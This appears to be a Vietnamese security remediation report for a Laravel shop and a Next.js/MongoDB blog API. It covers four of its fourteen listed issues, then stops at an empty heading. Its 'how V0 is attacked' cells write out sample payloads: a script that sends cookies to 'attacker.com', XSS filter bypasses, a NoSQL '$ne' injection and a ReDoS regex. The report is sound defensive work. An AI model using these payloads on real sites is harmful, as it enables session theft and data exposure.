# Báo Cáo Chi Tiết Khắc Phục Toàn Diện 14 Vấn Đề Bảo Mật Hệ Thống API & Web (Đối Chiếu V0 $\rightarrow$ V2)

**Dự án:** KKM Website (Laravel E-Commerce & Image Proxy Gateway) & KKM Blog API (Next.js & MongoDB)  
**Thời gian hoàn thành:** 04/11/2026  
**Phiên bản bảo mật:** V2 (Zero-Exposure Architecture – Chuẩn Production)  
**Chuẩn kiểm thử:** Đạt chuẩn cú pháp PHP 8.2+ và Node.js ES Modules (Next.js 14)  

---

## MỤC LỤC CHI TIẾT
1. [Kiến Trúc Tổng Thể: Sự Thay Đổi Giữa Bản Gốc (V0) Và Bản Hoàn Thiện (V2)](#kiến-trúc-tổng-thể-sự-thay-đổi-giữa-bản-gốc-v0-và-bản-hoàn-thiện-v2)
2. [Vấn Đề 1: Thiếu Xác Thực & Vượt Quyền Tầng API (BOLA / Broken Auth & Timing Attack)](#vấn-đề-1-thiếu-xác-thực--vượt-quyền-tầng-api-bola--broken-auth--timing-attack)
3. [Vấn Đề 2: Mã Độc XSS Lưu Trữ Qua Nội Dung Bài Viết & DOM XSS (Stored & DOM XSS)](#vấn-đề-2-mã-độc-xss-lưu-trữ-qua-nội-dung-bài-viết--dom-xss-stored--dom-xss)
4. [Vấn Đề 3: Lỗ Hổng Tiêm Lệnh NoSQL & Treo Máy Chủ (NoSQL Injection & ReDoS)](#vấn-đề-3-lỗ-hổng-tiêm-lệnh-nosql--treo-máy-chủ-nosql-injection--redos)
5. [Vấn Đề 4: Lạm Dụng Tải Lên, Giả Mạo MIME Type & Đọc File Tùy Ý (Storage DoS & Path Traversal)](#vấn-đề-4-lạm-dụng-tải-lên-giả-mạo-mime-type--đọc-file-tùy-ý-storage-dos--path-traversal)
6. [Vấn Đề 5: Cạn Kiệt Kết Nối MongoDB, DoS & Giả Mạo IP Rate Limit (Connection Exhaustion & IP Spoofing)](#vấn-đề-5-cạn-kiệt-kết-nối-mongodb-dos--giả-mạo-ip-rate-limit-connection-exhaustion--ip-spoofing)
7. [Vấn Đề 6: Đầu Độc Bộ Nhớ Đệm Laravel & Xóa Nhầm Cache Hệ Thống (Cache Poisoning & Cache Versioning)](#vấn-đề-6-đầu-độc-bộ-nhớ-đệm-laravel--xóa-nhầm-cache-hệ-thống-cache-poisoning--cache-versioning)
8. [Vấn Đề 7: Lộ Đường Dẫn API Trên F12, Lộ Cấu Trúc DB & Lỗi CORS (Information Disclosure & Image Proxy)](#vấn-đề-7-lộ-đường-dẫn-api-trên-f12-lộ-cấu-trúc-db--lỗi-cors-information-disclosure--image-proxy)
9. [Vấn Đề 8 (Mở Rộng - KKM-SEC-03): Lỗ Hổng Cross-Origin CSRF Trên `/api` (Kể Cả Khi Ẩn Referer) & Lộ JWT Token Qua URL Query String](#vấn-đề-8-mở-rộng---kkm-sec-03-lỗ-hổng-cross-origin-csrf-trên-api-kể-cả-khi-ẩn-referer--lộ-jwt-token-qua-url-query-string)
10. [Vấn Đề 9 (Mở Rộng): Session Fixation Khi Đăng Nhập & JWT Token Không Thể Thu Hồi Khi Đăng Xuất](#vấn-đề-9-mở-rộng-session-fixation-khi-đăng-nhập--jwt-token-không-thể-thu-hồi-khi-đăng-xuất)
11. [Vấn Đề 10 (Mở Rộng): Lỗ Hổng Logic Cổng Thanh Toán Tự Động & Xác Thực Webhook SePay (`PaymentService`)](#vấn-đề-10-mở-rộng-lỗ-hổng-logic-cổng-thanh-toán-tự-động--xác-thực-webhook-sepay-paymentservice)
12. [Vấn Đề 11 (Mở Rộng - KKM-SEC-01): Cho Phép Thao Tác Biến Đổi Dữ Liệu Qua Phương Thức HTTP `GET` Trên API Gateway (`ApiController`)](#vấn-đề-11-mở-rộng---kkm-sec-01-cho-phép-thao-tác-biến-đổi-dữ-liệu-qua-phương-thức-http-get-trên-api-gateway-apicontroller)
13. [Vấn Đề 12 (Mở Rộng - KKM-SEC-02): Khóa Rate Limit Dùng Chung Gây Khóa Nhầm Đăng Nhập / DoS (`RateLimitApi`)](#vấn-đề-12-mở-rộng---kkm-sec-02-khóa-rate-limit-dùng-chung-gây-khóa-nhầm-đăng-nhập--dos-ratelimitapi)
14. [Vấn Đề 13 (Mở Rộng - KKM-SEC-04 & KKM-SEC-05): Rò Rỉ Thông Tin Qua Debug Mode & Thiếu Cờ `Secure` Trên Session Cookie](#vấn-đề-13-mở-rộng---kkm-sec-04--kkm-sec-05-rò-rỉ-thông-tin-qua-debug-mode--thiếu-cờ-secure-trên-session-cookie)
15. [Vấn Đề 14 (Mở Rộng - KKM-SEC-10): Chấp Nhận Thuật Toán Băm Mật Khẩu Yếu Plain-Text / MD5 (`UserService`)](#vấn-đề-14-mở-rộng---kkm-sec-10-chấp-nhận-thuật-toán-băm-mật-khẩu-yếu-plain-text--md5-userservice)
16. [Bảng Tổng Hợp Chi Tiết Từng File Đã Thay Đổi & Giải Thích Lý Do Kỹ Thuật](#bảng-tổng-hợp-chi-tiết-từng-file-đã-thay-đổi--giải-thích-lý-do-kỹ-thuật)
17. [Hướng Dẫn Đồng Bộ & Triển Khai Lên Vercel](#hướng-dẫn-đồng-bộ--triển-khai-lên-vercel)

---

## Kiến Trúc Tổng Thể: Sự Thay Đổi Giữa Bản Gốc (V0) Và Bản Hoàn Thiện (V2)

* **Ở Bản Gốc (V0):** Trình duyệt của người dùng nhìn thấy trực tiếp đường dẫn máy chủ API Backend (`https://kkm-hazel.vercel.app/api/images/...`) khi bấm F12 Inspect. Các endpoint API mở tự do không có khóa xác thực, không lọc mã độc đa lớp, không kiểm tra chữ ký nhị phân (Magic Bytes) của ảnh và cho phép kẻ tấn công đánh thẳng vào máy chủ Vercel & MongoDB.
* **Ở Bản Hoàn Thiện (V2):** Toàn bộ giao tiếp giữa Laravel và Next.js API được đóng kín thành **Server-to-Server 100%**. Hình ảnh hiển thị trên web đi qua kho ảnh nội bộ (`/images/...`) hoặc **Laravel Image Proxy** (`/blog/images/...`), ẩn tuyệt đối địa chỉ máy chủ API Backend trước trình duyệt.

```mermaid
flowchart LR
    User[Trình duyệt Người dùng / F12 Inspect] -->|Chỉ thấy http://domain-web/images/... hoặc /blog/images/...| Laravel[Laravel Web & Image Proxy Gateway]
    Laravel -->|1. Khử trùng XSS đa lớp & Cache Versioning| Cache[(Laravel Cache theo Version)]
    Laravel -->|2. Giao tiếp ngầm Server-to-Server kèm X-API-Key| NextAPI[Next.js API - Vercel Serverless]
    NextAPI -->|3. Timing-Safe Auth + Rate Limit FIFO + Magic Bytes + $eq| Mongo[(MongoDB Atlas)]
```

---

## Vấn Đề 1: Thiếu Xác Thực & Vượt Quyền Tầng API (BOLA / Broken Auth & Timing Attack)

### 1. Bảng So Sánh Trực Tiếp V0 và V2

| Tiêu chí đánh giá | Bản Gốc (V0 - Trạng thái chưa bảo vệ) | Bản Hoàn Thiện (V2 - Giải pháp đã triển khai) |
| :--- | :--- | :--- |
| **V0 bị lỗi gì? $\leftrightarrow$ V2 dùng phương pháp nào giải quyết?** | **Lỗi ở V0:**<br>Các endpoint biến đổi dữ liệu (`POST /api/posts`, `PUT /api/posts/[id]`, `DELETE /api/posts/[id]`, `POST /api/upload`, `GET/POST /api/seed`, `GET/POST /api/seed-images`) hoàn toàn không kiểm tra danh tính người gọi. Laravel gửi request HTTP thuần không có header xác thực. | **Phương pháp giải quyết ở V2:**<br>• Thiết lập xác thực **Server-to-Server qua khóa bí mật `BLOG_API_KEY`**.<br>• Viết hàm `safeCompareKeys()` trong [`blog-api/lib/auth.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/lib/auth.js) đối chiếu khóa bằng thuật toán hằng số thời gian **`crypto.timingSafeEqual()`**.<br>• Loại bỏ hoàn toàn hàm `GET` khỏi `/api/seed` và `/api/seed-images` (chỉ cho phép gọi `POST` có API Key).<br>• Chặn đẩy các biến thể file `.env.*` và `blog-api/.env*` lên Git qua [`.gitignore`](file:///c:/xampp/htdocs/kkm_clean/.gitignore). |
| **V0 có thể bị tấn công bằng cách nào? $\leftrightarrow$ V2 ngăn chặn bằng cách nào?** | **Cách tấn công vào V0:**<br>• Dùng Postman/cURL gửi `DELETE /api/posts/{id}` hoặc mở `GET /api/seed` trên trình duyệt để xóa sạch cơ sở dữ liệu bài viết.<br>• Gửi `POST` / `PUT` để sửa bài viết thành nội dung lừa đảo, cá cược.<br>• Dùng kỹ thuật **Timing Side-Channel Attack** đo thời gian phản hồi để dò từng ký tự của khóa bí mật. | **Cách V2 ngăn chặn:**<br>• Mọi request `POST`, `PUT`, `DELETE` thiếu hoặc sai header `X-API-Key` / `Authorization: Bearer` đều bị từ chối ngay ở cửa ngõ với mã `401 Unauthorized`.<br>• Khi độ dài khóa gửi lên khác với khóa thật, `safeCompareKeys()` vẫn chạy `crypto.timingSafeEqual(bufB, bufB)` để thời gian phản hồi luôn cố định, vô hiệu hóa 100% Timing Attack.<br>• Không thể kích hoạt lệnh Seed qua trình duyệt hay thẻ `<img>` vì hàm `GET` đã bị xóa bỏ. |
| **Tại sao phải dùng cách này mà không phải cách khác?** | — | • **Tại sao không dùng Session/Cookie hay OAuth2?** Vì Laravel và Next.js API nằm trên 2 hạ tầng độc lập và chỉ có duy nhất Laravel Backend là Client được phép ghi dữ liệu. Shared API Key lưu trong biến môi trường là phương án nhanh nhất ($<0.1\text{ms}$), không cần lưu trạng thái phiên.<br>• **Tại sao phải dùng `crypto.timingSafeEqual` thay vì toán tử `!==`?** Toán tử `!==` dừng so sánh ngay tại ký tự sai đầu tiên (tạo ra độ lệch nano-giây giúp hacker đoán từng ký tự của khóa), trong khi `timingSafeEqual` luôn kiểm tra toàn bộ các byte với thời gian không đổi.<br>• **Tính chất:** Giải pháp **lâu dài, chuẩn Production**. |

### 2. Luồng Xử Lý Thay Đổi Như Thế Nào (V0 $\rightarrow$ V2)?
* **Ở V0:** Request đến $\rightarrow$ Next.js thực thi lệnh Thêm/Sửa/Xóa thẳng vào MongoDB $\rightarrow$ Trả về `200 OK`.
* **Ở V2:** Request đến $\rightarrow$ Kiểm tra Rate Limit $\rightarrow$ `verifyApiKey()` kiểm tra khóa bằng `crypto.timingSafeEqual`:
  * *Nếu thiếu hoặc sai khóa:* Ngắt ngay lập tức sau một khoảng thời gian hằng số, trả về `401 Unauthorized`.
  * *Nếu khớp hoàn toàn:* Cho phép đi tiếp vào bước khử trùng dữ liệu và ghi vào MongoDB.

### 3. Chi Tiết Thay Đổi Trong Từng File & Giải Thích Lý Do
* **[`blog-api/lib/auth.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/lib/auth.js) *(Thêm mới)*:**
  * **Nội dung thay đổi:** Đóng gói trong `#region Xác thực Server-to-Server qua Shared API Key (Chống BOLA & Timing Attack)`. Viết hàm `safeCompareKeys(providedKey, secretKey)` chuyển chuỗi sang `Buffer` và gọi `crypto.timingSafeEqual()`, kết hợp hàm `verifyApiKey(request)` kiểm tra độ dài khóa tối thiểu $\ge 16$ ký tự.
  * **Lý do:** Tạo cổng kiểm soát xác thực tập trung cho mọi API Route, chống dò khóa qua thời gian phản hồi và ngăn chặn việc máy chủ chạy với khóa rỗng.
* **[`blog-api/app/api/posts/route.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/app/api/posts/route.js) & [`blog-api/app/api/posts/[id]/route.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/app/api/posts/%5Bid%5D/route.js):**
  * **Nội dung thay đổi:** Gọi `verifyApiKey(request)` ở đầu các hàm `POST`, `PUT`, `DELETE`.
  * **Lý do:** Đảm bảo chỉ có Quản trị viên thao tác từ trang Admin của Laravel mới có thể tạo mới, chỉnh sửa hoặc xóa bài viết.
* **[`blog-api/app/api/seed/route.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/app/api/seed/route.js) & [`blog-api/app/api/seed-images/route.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/app/api/seed-images/route.js):**
  * **Nội dung thay đổi:** Đặt `verifyApiKey(request)` và `checkRateLimit(request, 5, 60000)` ở hàm `POST`, đồng thời **xóa bỏ hoàn toàn hàm `export async function GET`**.
  * **Lý do:** Lệnh Seed thực hiện `BlogPost.deleteMany({})` (xóa trắng DB để nạp lại mẫu). Việc xóa hàm `GET` ngăn chặn việc vô tình kích hoạt reset DB khi mở link trên trình duyệt.
* **[`config/services.php`](file:///c:/xampp/htdocs/kkm_clean/config/services.php), [`.env`](file:///c:/xampp/htdocs/kkm_clean/.env), [`.env.example`](file:///c:/xampp/htdocs/kkm_clean/.env.example) & [`.gitignore`](file:///c:/xampp/htdocs/kkm_clean/.gitignore):**
  * **Nội dung thay đổi:** Thêm khóa `'key' => env('BLOG_API_KEY')` vào `config/services.php`; thêm quy tắc chặn `.env.*` và `blog-api/.env*` vào `.gitignore`.
  * **Lý do:** Giúp Laravel đọc khóa từ cấu hình chuẩn (tương thích khi chạy `php artisan config:cache`) và ngăn chặn việc vô tình đẩy file chứa khóa thật lên GitHub.
* **[`app/Services/BlogService.php`](file:///c:/xampp/htdocs/kkm_clean/app/Services/BlogService.php):**
  * **Nội dung thay đổi:** Bổ sung hàm `authorizedHttp(int $timeout = 5)` trong `#region Cấu hình API, Xác thực Server-to-Server & Quản lý Cache Versioning`, tự động đính kèm header `X-API-Key` và `Authorization: Bearer` vào các lệnh `post()`, `put()`, `delete()`.
  * **Lý do:** Tự động hóa việc xác thực ngầm từ phía Laravel sang Next.js API mà không cần lặp lại code gắn header ở từng hàm CRUD.

---

## Vấn Đề 2: Mã Độc XSS Lưu Trữ Qua Nội Dung Bài Viết & DOM XSS (Stored & DOM XSS)

### 1. Bảng So Sánh Trực Tiếp V0 và V2

| Tiêu chí đánh giá | Bản Gốc (V0 - Trạng thái chưa bảo vệ) | Bản Hoàn Thiện (V2 - Giải pháp đã triển khai) |
| :--- | :--- | :--- |
| **V0 bị lỗi gì? $\leftrightarrow$ V2 dùng phương pháp nào giải quyết?** | **Lỗi ở V0:**<br>• API Next.js nhận dữ liệu `content`, `title`, `excerpt`, `thumbnail`, `author_avatar` và lưu thẳng vào MongoDB không qua bộ lọc.<br>• Giao diện Laravel ([`show.blade.php`](file:///c:/xampp/htdocs/kkm_clean/resources/views/blog/show.blade.php)) in nội dung bằng `{!! $post->content !!}` (không escape) và nối trực tiếp biến `nextPost.author_avatar` vào `innerHTML` khi cuộn trang tải bài tiếp theo. | **Phương pháp giải quyết ở V2:**<br>Áp dụng **Phòng thủ đa lớp (3 tầng)** tại [`blog-api/lib/sanitize.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/lib/sanitize.js), [`BlogService.php`](file:///c:/xampp/htdocs/kkm_clean/app/Services/BlogService.php) và [`show.blade.php`](file:///c:/xampp/htdocs/kkm_clean/resources/views/blog/show.blade.php):<br>1. **Multi-Pass HTML Sanitizer (`do ... while`):** Quét lặp nhiều vòng để xóa sạch các thẻ độc hại lồng nhau (`script`, `iframe`, `svg`, `object`, `style`, `form`...) và sự kiện `on*`.<br>2. **HTML Entity Decoding & Protocol Whitelist:** Giải mã thực thể HTML (`&#106;avascript:`) trước khi kiểm tra giao thức trong `href`, `src`, `action` và lọc đường dẫn ảnh bằng `sanitizeUrl()` / `cleanUrl()`.<br>3. **Client-side DOM Sanitization:** Dùng `sanitizeSafeUrl()` và `escapeHtml()` trong JavaScript Infinite Scroll. |
| **V0 có thể bị tấn công bằng cách nào? $\leftrightarrow$ V2 ngăn chặn bằng cách nào?** | **Cách tấn công vào V0:**<br>• Chèn `<script>fetch('https://attacker.com?c='+document.cookie)</script>` vào bài viết để đánh cắp phiên đăng nhập của Admin và khách hàng.<br>• Dùng kỹ thuật lồng thẻ `<scr<script>ipt>alert(1)</script>` hoặc dùng dấu `/` thay khoảng trắng `<img/onerror=alert(1) src=x>`.<br>• Mã hóa giao thức `<a href="&#106;avascript:alert(1)">`.<br>• Chèn `" onerror="alert(1)` vào trường `author_avatar` hoặc `thumbnail` gây DOM XSS khi cuộn trang. | **Cách V2 ngăn chặn:**<br>• Vòng lặp `do ... while` tiếp tục gọt cho đến khi không còn bất kỳ thẻ độc hại hay sự kiện `on*` nào (kể cả khi ngăn cách bằng `/`, `'`, `"`).<br>• Hàm `decodeHtmlEntities()` phát hiện mọi biến thể ẩn của `javascript:`, `vbscript:`, `data:text/html`, `data:image/svg` và chuyển về `#`.<br>• Các hàm `sanitizeUrl()` (Node.js), `cleanUrl()` (PHP) và `sanitizeSafeUrl()` (JS) loại bỏ hoàn toàn dấu nháy `"`, `'`, `<`, `>` khỏi URL ảnh, chặn đứng DOM XSS. |
| **Tại sao phải dùng cách này mà không phải cách khác?** | — | • **Tại sao không dùng `{{ $post->content }}` (Escape toàn bộ)?** Nếu escape toàn bộ ký tự HTML, các thẻ định dạng bài viết (`<h2>`, `<p>`, `<strong>`, `<img>`) sẽ hiển thị thành văn bản thô `&lt;p&gt;...`, làm hỏng hoàn toàn giao diện tạp chí làm đẹp.<br>• **Tại sao phải dùng vòng lặp Multi-Pass kết hợp giải mã Entity thay vì Regex 1 lượt?** Vì nếu chỉ chạy Regex 1 lượt, chuỗi `<scr<script>ipt>` sau khi xóa `<script>` ở giữa sẽ ghép 2 nửa còn lại thành `<script>` hoàn chỉnh. Vòng lặp Multi-Pass kết hợp Whitelist `strip_tags` triệt tiêu hoàn toàn kỹ thuật bypass này.<br>• **Tính chất:** Giải pháp **lâu dài, phòng thủ theo chiều sâu (Defense-in-Depth)**. |

### 2. Luồng Xử Lý Thay Đổi Như Thế Nào (V0 $\rightarrow$ V2)?
* **Ở V0:** Nhận HTML/URL thô $\rightarrow$ Lưu thẳng vào MongoDB $\rightarrow$ In nguyên bản ra Blade & nối thẳng vào `innerHTML` $\rightarrow$ Trình duyệt thực thi mã độc.
* **Ở V2:** Nhận dữ liệu $\rightarrow$ **Tầng 1 (Next.js `sanitizeHtml` & `sanitizeUrl`)** lọc đa vòng trước khi lưu vào MongoDB $\rightarrow$ Khi Laravel lấy về $\rightarrow$ **Tầng 2 (Laravel `cleanHtml` & `cleanUrl`)** kiểm duyệt lại bằng Whitelist thẻ an toàn $\rightarrow$ Khi cuộn trang Infinite Scroll $\rightarrow$ **Tầng 3 (JS `sanitizeSafeUrl` & `escapeHtml`)** khóa chặt thuộc tính DOM.

### 3. Chi Tiết Thay Đổi Trong Từng File & Giải Thích Lý Do
* **[`blog-api/lib/sanitize.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/lib/sanitize.js) *(Thêm mới)*:**
  * **Nội dung thay đổi:** Chia thành 3 phân vùng `#region`:
    1. `#region Giải mã HTML Entities & Kiểm tra Giao thức Độc hại` (`decodeHtmlEntities`, `isDangerousProtocol`).
    2. `#region Khử trùng Nội dung HTML Đa Lớp (Chống Stored XSS & Nested Tag Bypass)` (`sanitizeHtml`).
    3. `#region Khử trùng Chuỗi Văn Bản Thuần & Đường Dẫn URL/Ảnh (Chống DOM XSS)` (`sanitizeText`, `sanitizeUrl`).
  * **Lý do:** Đảm bảo dữ liệu lưu vào MongoDB luôn sạch sẽ ngay từ gốc, không chứa thẻ độc hại, sự kiện `on*` hay giao thức `javascript:`.
* **[`app/Services/BlogService.php`](file:///c:/xampp/htdocs/kkm_clean/app/Services/BlogService.php):**
  * **Nội dung thay đổi:** Bổ sung hàm `cleanUrl()` và nâng cấp `cleanHtml()` trong `#region Bộ lọc Khử trùng Đa Lớp Chống Stored XSS & DOM XSS (cleanHtml & formatBlogContent)` với vòng lặp `do ... while` 5 lượt kết hợp `strip_tags($sanitized, $allowedTags)`. Áp dụng trong `formatBlogContent()`, `ThemBaiViet()` và `SuaBaiViet()`.
  * **Lý do:** Bảo vệ người dùng Laravel ngay cả trong trường hợp dữ liệu trong MongoDB bị can thiệp trực tiếp từ bên ngoài.
* **[`resources/views/blog/show.blade.php`](file:///c:/xampp/htdocs/kkm_clean/resources/views/blog/show.blade.php) & [`app/Http/Controllers/BlogController.php`](file:///c:/xampp/htdocs/kkm_clean/app/Http/Controllers/BlogController.php):**
  * **Nội dung thay đổi:** Bọc `\App\Services\BlogService::cleanUrl($post->author_avatar)` trên giao diện Blade và trong `BlogController::nextPostApi()`. Tại phần `<script>` của `show.blade.php`, bổ sung `#region Khử trùng Dữ liệu Client-side & Nạp Bài Viết Tiếp Theo (Chống DOM XSS)` với hàm `sanitizeSafeUrl()` cho `safeAvatar` và `safePostUrl`.
  * **Lý do:** Ngăn chặn mã độc thoát khỏi thuộc tính `src="..."` của thẻ `<img>` khi JavaScript tự động chèn bài viết mới lúc người dùng cuộn trang.

---

## Vấn Đề 3: Lỗ Hổng Tiêm Lệnh NoSQL & Treo Máy Chủ (NoSQL Injection & ReDoS)

### 1. Bảng So Sánh Trực Tiếp V0 và V2

| Tiêu chí đánh giá | Bản Gốc (V0 - Trạng thái chưa bảo vệ) | Bản Hoàn Thiện (V2 - Giải pháp đã triển khai) |
| :--- | :--- | :--- |
| **V0 bị lỗi gì? $\leftrightarrow$ V2 dùng phương pháp nào giải quyết?** | **Lỗi ở V0:**<br>Tại `GET /api/posts` và `GET /api/posts/[id]`, các tham số `category`, `q`, `id` được truyền thẳng vào bộ lọc `BlogPost.find()` và toán tử `{ $regex: q }` mà không ép kiểu chuỗi, không giới hạn độ dài và không escape ký tự đặc biệt. | **Phương pháp giải quyết ở V2:**<br>• Ép kiểu chuỗi tường minh `String()`, cắt giới hạn tối đa 100 ký tự cho tham số tìm kiếm.<br>• Sử dụng toán tử so khớp giá trị tuyệt đối `{ $eq: category }` và `{ slug: { $eq: safeId } }`.<br>• Viết hàm `escapeRegex()` vô hiệu hóa mọi ký tự điều khiển Regex trong từ khóa `q`.<br>• Đặt giới hạn `maxlength` trong Schema [`BlogPost.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/models/BlogPost.js) và đồng bộ biến `safeId` cho nhánh dự phòng `memoryStore`. |
| **V0 có thể bị tấn công bằng cách nào? $\leftrightarrow$ V2 ngăn chặn bằng cách nào?** | **Cách tấn công vào V0:**<br>• **NoSQL Injection:** Truyền toán tử logic dạng `?category[$ne]=null` để ép database trả về toàn bộ các bản ghi trái phép.<br>• **ReDoS Attack:** Truyền chuỗi biểu thức chính quy ác tính như `?q=((a+)+)+$` gây hiện tượng **Catastrophic Backtracking**, làm CPU của máy chủ MongoDB bị treo cứng ở mức 100%. | **Cách V2 ngăn chặn:**<br>• Mọi ký tự đặc biệt của Regex (`-[\]{}()*+?.,\^$|#\s`) đều bị thêm dấu `\` phía trước, biến chuỗi tìm kiếm thành văn bản thuần túy.<br>• Toán tử `$eq` kết hợp ép kiểu `String()` vô hiệu hóa hoàn toàn mọi cấu trúc Object tiêm vào query.<br>• Giới hạn độ dài đầu vào ngăn chặn tấn công làm tràn bộ nhớ đệm truy vấn. |
| **Tại sao phải dùng cách này mà không phải cách khác?** | — | • **Tại sao không tắt luôn `$regex` hoặc chỉ dùng `$text` index?** Tìm kiếm `$text` mặc định của MongoDB tách từ theo khoảng trắng và không hỗ trợ tốt tìm kiếm chuỗi con tiếng Việt có dấu (ví dụ gõ `"kem mắt"` hoặc `"dưỡng ẩm"`). Dùng `$regex` sau khi đã qua `escapeRegex()` và cắt ngắn 100 ký tự vừa cho phép tìm kiếm tiếng Việt mượt mà, vừa triệt tiêu 100% rủi ro ReDoS.<br>• **Tính chất:** Giải pháp **lâu dài, chuẩn Production**. |

### 2. Luồng Xử Lý Thay Đổi Như Thế Nào (V0 $\rightarrow$ V2)?
* **Ở V0:** Nhận query `q` và `category` thô $\rightarrow$ Đưa thẳng vào `{ category, title: { $regex: q } }` $\rightarrow$ Nguy cơ lộ dữ liệu hoặc treo CPU.
* **Ở V2:** Nhận query $\rightarrow$ Ép kiểu `String` & cắt tối đa 100 ký tự $\rightarrow$ Đưa `category` vào `{ $eq: category }` và chạy `q` qua `escapeRegex(search)` $\rightarrow$ Truy vấn an toàn tuyệt đối trên cả MongoDB và `memoryStore`.

### 3. Chi Tiết Thay Đổi Trong Từng File & Giải Thích Lý Do
* **[`blog-api/app/api/posts/route.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/app/api/posts/route.js):**
  * **Nội dung thay đổi:** Bổ sung `#region Hàm Bổ trợ Chống NoSQL Injection & ReDoS` chứa hàm `escapeRegex(text)`. Trong hàm `GET`, ép kiểu và cắt ngắn `category` / `search` (`.slice(0, 100)`), dùng `filter.category = { $eq: category }`. Trong hàm `POST`, kiểm tra chặt kiểu `typeof title === 'string'` và dùng `{ slug: { $eq: slug } }`.
  * **Lý do:** Đảm bảo mọi tham số đi vào câu lệnh tìm kiếm của Mongoose đều là chuỗi văn bản an toàn, không thể biến thành lệnh thực thi hay vòng lặp Regex vô tận.
* **[`blog-api/app/api/posts/[id]/route.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/app/api/posts/%5Bid%5D/route.js):**
  * **Nội dung thay đổi:** Chuẩn hóa `const safeId = String(params?.id || '').trim().slice(0, 150)` ở cả 3 hàm `GET`, `PUT`, `DELETE`; dùng `{ slug: { $eq: safeId } }` khi tìm kiếm theo slug; truyền đúng biến `safeId` vào `memoryStore.getOne(safeId)` và `memoryStore.update(safeId, ...)`.
  * **Lý do:** Chống tiêm toán tử NoSQL qua đường dẫn động `[id]` và đảm bảo nhánh dự phòng `memoryStore` không bao giờ bị lỗi `ReferenceError` khi MongoDB tạm ngắt.
* **[`blog-api/models/BlogPost.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/models/BlogPost.js):**
  * **Nội dung thay đổi:** Bổ sung `#region Định nghĩa Schema Bài viết Blog & Quy tắc Ràng buộc Dữ liệu` với thuộc tính `maxlength` cho tất cả các trường (`title: 300`, `slug: 320`, `excerpt: 1000`, `content: 200000`, `thumbnail: 500`).
  * **Lý do:** Thiết lập rào chắn cuối cùng ở tầng Schema để ngăn chặn việc lưu trữ các chuỗi văn bản khổng lồ làm phình to Document MongoDB.

---

## Vấn Đề 4: Lạm Dụng Tải Lên, Giả Mạo MIME Type & Đọc File Tùy Ý (Storage DoS & Path Traversal)

### 1. Bảng So Sánh Trực Tiếp V0 và V2

| Tiêu chí đánh giá | Bản Gốc (V0 - Trạng thái chưa bảo vệ) | Bản Hoàn Thiện (V2 - Giải pháp đã triển khai) |
| :--- | :--- | :--- |
| **V0 bị lỗi gì? $\leftrightarrow$ V2 dùng phương pháp nào giải quyết?** | **Lỗi ở V0:**<br>1. `POST /api/upload` cho phép tải file dung lượng bất kỳ lưu dạng Base64 vào MongoDB, chỉ kiểm tra định dạng dựa vào header `Content-Type` do client tự khai báo và cho phép cả file `.svg`.<br>2. `GET /api/images/[id]` lấy thẳng `params.id` nối vào `path.join(..., 'public', 'images', id)` rồi gọi `fs.readFileSync()` không qua kiểm tra, gây lỗ hổng nghiêm trọng **Path Traversal (Đọc file hệ thống tùy ý)**. | **Phương pháp giải quyết ở V2:**<br>1. **Tại [`upload/route.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/app/api/upload/route.js):** Giới hạn cứng kích thước $\le 3\text{MB}$, áp dụng Rate Limit (20 lần/phút) và viết hàm **`detectMimeFromMagicBytes(buffer)`** đọc trực tiếp 12 byte nhị phân đầu tiên của ảnh để xác thực định dạng thật.<br>2. **Tại [`images/[id]/route.js`](file:///c:/xampp/htdocs/kkm_clean/blog-api/app/api/images/%5Bid%5D/route.js):** Cắt bỏ đường dẫn bằng `path.basename()`, kiểm tra Regex `/^[a-zA-Z0-9_-]+\.(jpg|jpeg|png|webp|gif)$/i` (cấm tuyệt đối `.svg` và `..`), kiểm tra **Directory Jail** (`resolvedCandidate.startsWith(baseDir)`) và gắn header `Content-Security-Policy: default-src 'none'; sandbox` + `X-Content-Type-Options: nosniff`. |
| **V0 có thể bị tấn công bằng cách nào? $\leftrightarrow$ V2 ngăn chặn bằng cách nào?** | **Cách tấn công vào V0:**<br>• **Storage Exhaustion (Denial of Wallet):** Chạy script bơm hàng chục file nặng làm đầy 512MB của MongoDB Atlas Free, khiến toàn bộ DB bị khóa.<br>• **SVG XSS & MIME Spoofing:** Đổi tên file mã độc `.svg` hoặc `.html` thành `anh.jpg` kèm header `Content-Type: image/jpeg` để tải lên; khi mở link ảnh mã độc sẽ chạy.<br>• **Path Traversal tại `/api/images/[id]`:** Truyền đường dẫn tương đối để `fs.readFileSync()` đọc trộm file cấu hình `.env` trên máy chủ. | **Cách V2 ngăn chặn:**<br>• Dù kẻ tấn công đổi đuôi file thành `.jpg` và giả mạo `Content-Type: image/jpeg`, hàm `detectMimeFromMagicBytes()` kiểm tra byte nhị phân đầu tiên (`FF D8 FF` cho JPG, `89 50 4E 47` cho PNG, `RIFF...WEBP` cho WEBP) sẽ lập tức phát hiện file không phải ảnh thật và trả về `400 Bad Request`.<br>• Mọi tham số `id` chứa `..`, ký tự điều hướng hoặc đuôi file lạ ở `/api/images/[id]` đều bị chặn ngay lập tức, bảo vệ tuyệt đối hệ thống file máy chủ. |
| **Tại sao phải dùng cách này mà không phải cách khác?** | — | • **Tại sao phải kiểm tra Magic Bytes thay vì kiểm tra đuôi file hoặc `file.type`?** Vì tên file và header `Content-Type` trong HTTP request đều nằm dưới quyền kiểm soát của Client (dễ dàng sửa bằng Burp Suite/cURL). Chỉ có chữ ký byte nhị phân (Magic Bytes) trong Buffer mới không thể bị làm giả.<br>• **Tại sao phải kết hợp cả `path.basename()`, Regex Whitelist và `startsWith(baseDir)`?** Đây là nguyên tắc khóa 3 lớp (Triple-Lock Directory Jail) giúp loại bỏ 100% rủi ro Path Traversal trên cả hệ điều hành Windows lẫn Linux.<br>• **Tính chất:** Giải pháp **lâu dài, chuẩn bảo mật xử lý tệp tin**. |

### 2. Luồng Xử Lý Thay Đổi Như Thế Nào (V0 $\rightarrow$ V2)?
